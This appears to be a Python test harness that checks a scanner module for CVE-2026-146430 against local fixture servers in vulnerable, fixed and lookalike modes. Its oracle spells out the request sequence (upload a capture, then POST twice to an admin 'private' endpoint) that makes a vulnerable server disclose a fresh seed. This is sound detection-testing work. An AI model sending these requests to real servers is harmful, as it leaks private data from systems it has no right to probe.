"""Independent oracle and registered-detector validation for CVE-2026-146430.

The oracle uses only the standard library and asserts the raw HTTP responses.
The detector is then run through its registered ``accept``/``check`` path
against the same fixture.  Results are printed as JSON.
"""

from __future__ import annotations

import http.client
import json
import subprocess
import sys
import typing
from pathlib import Path

from agent import definitions
from agent.exploits import cve_2026_146430

HERE = Path(__file__).resolve().parent
SERVER = HERE / "server.py"
BOUNDARY = "----asteroid-boundary"
BODY = (
    f"--{BOUNDARY}\r\n"
    'Content-Disposition: form-data; name="har_file"; filename="0.har"\r\n'
    "Content-Type: application/json\r\n\r\n"
    '{"log":{"version":"1.2"}}\r\n'
    f"--{BOUNDARY}--\r\n"
).encode()


class Fixture:
    """A fixture server subprocess."""

    def __init__(self, mode: str) -> None:
        self.process = subprocess.Popen(
            [sys.executable, str(SERVER), "--mode", mode, "--port", "0"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        assert self.process.stdout is not None
        line = self.process.stdout.readline().strip()
        if not line.startswith("READY "):
            raise RuntimeError(f"fixture did not start: {line!r}")
        self.port = int(line.split()[1])

    def close(self) -> None:
        self.process.terminate()
        self.process.wait(timeout=10)


def _request(
    port: int, method: str, path: str, body: bytes | None = None
) -> tuple[int, dict[str, str], bytes]:
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
    headers = {}
    if body is not None:
        headers["Content-Type"] = f"multipart/form-data; boundary={BOUNDARY}"
        headers["Content-Length"] = str(len(body))
    connection.request(method, path, body=body, headers=headers)
    response = connection.getresponse()
    payload = response.read()
    result = response.status, {k.lower(): v for k, v in response.getheaders()}, payload
    connection.close()
    return result


def oracle(port: int, mode: str) -> dict[str, typing.Any]:
    """Assert the raw behaviour independently of the detector."""
    status, headers, body = _request(port, "GET", "/")
    assert status == 200 and b"lk-footer-version" in body
    status, headers, _ = _request(port, "POST", "/submit_capture", BODY)
    assert status == 302
    location = headers.get("location", "")
    assert location.startswith("/tree/")
    capture_uuid = location.rsplit("/", 1)[-1]

    status, _, body = _request(port, "POST", f"/admin/{capture_uuid}/private", b"")
    assert status == 200
    first = json.loads(body)["seed"]
    assert first

    status, headers, body = _request(
        port, "POST", f"/admin/{capture_uuid}/private", b""
    )
    if mode == "vulnerable":
        assert status == 200
        second = json.loads(body)["seed"]
        assert second and second != first
        return {
            "mode": mode,
            "capture": capture_uuid,
            "second_status": status,
            "disclosed": True,
        }
    assert status == 302
    assert "seed" not in body.decode()
    return {
        "mode": mode,
        "capture": capture_uuid,
        "second_status": status,
        "disclosed": False,
    }


def detector(port: int, mode: str) -> dict[str, typing.Any]:
    """Run the registered detector against the same fixture."""
    target = definitions.Target("http", "127.0.0.1", port)
    subject = cve_2026_146430.CVE2026146430Exploit()
    accepted = subject.accept(target)
    findings = subject.check(target) if accepted else []
    expected = mode == "vulnerable"
    if mode == "lookalike":
        expected = False
    return {
        "mode": mode,
        "accepted": accepted,
        "findings": len(findings),
        "expected_finding": expected,
        "pass": (len(findings) == 1) == expected,
    }


def main() -> None:
    results = []
    for mode in ("vulnerable", "fixed", "lookalike"):
        fixture = Fixture(mode)
        try:
            if mode != "lookalike":
                results.append({"oracle": oracle(fixture.port, mode)})
            results.append({"detector": detector(fixture.port, mode)})
        finally:
            fixture.close()
    print(json.dumps(results, indent=2))
    assert all(item["detector"]["pass"] for item in results if "detector" in item)


if __name__ == "__main__":
    main()
